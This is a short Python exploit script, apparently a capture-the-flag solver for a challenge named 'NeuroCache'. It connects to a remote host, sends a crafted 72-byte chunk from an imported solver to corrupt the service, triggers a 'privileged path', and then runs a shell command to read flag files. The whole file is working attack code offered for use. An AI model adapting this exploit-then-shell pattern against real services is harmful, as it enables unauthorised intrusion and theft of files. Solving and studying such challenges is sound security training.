#!/usr/bin/env python3
"""One-off remote flag retrieval using the verified NeuroCache primitive."""
import socket
import sys

sys.path.insert(0, str(__import__("pathlib").Path(__file__).resolve().parents[1] / "solver"))
from solve import make_chunk


def recvuntil(sock, marker):
    data = b""
    while marker not in data:
        block = sock.recv(4096)
        if not block:
            raise EOFError(f"target closed before {marker!r}: {data!r}")
        data += block
    return data


with socket.create_connection(("172.31.102.101", 10029), timeout=10) as io:
    recvuntil(io, b"commands.\n")
    io.sendall(b"prompt 32 " + make_chunk().hex().encode() + b"\n")
    recvuntil(io, b"wrote 72 bytes\n")
    io.sendall(b"continue\n")
    recvuntil(io, b"[win] neurocache privileged path online\n")
    io.sendall(b"cat /flag* flag* 2>/dev/null; echo __REMOTE_DONE__\n")
    print(recvuntil(io, b"__REMOTE_DONE__\n").decode(errors="replace"), end="")
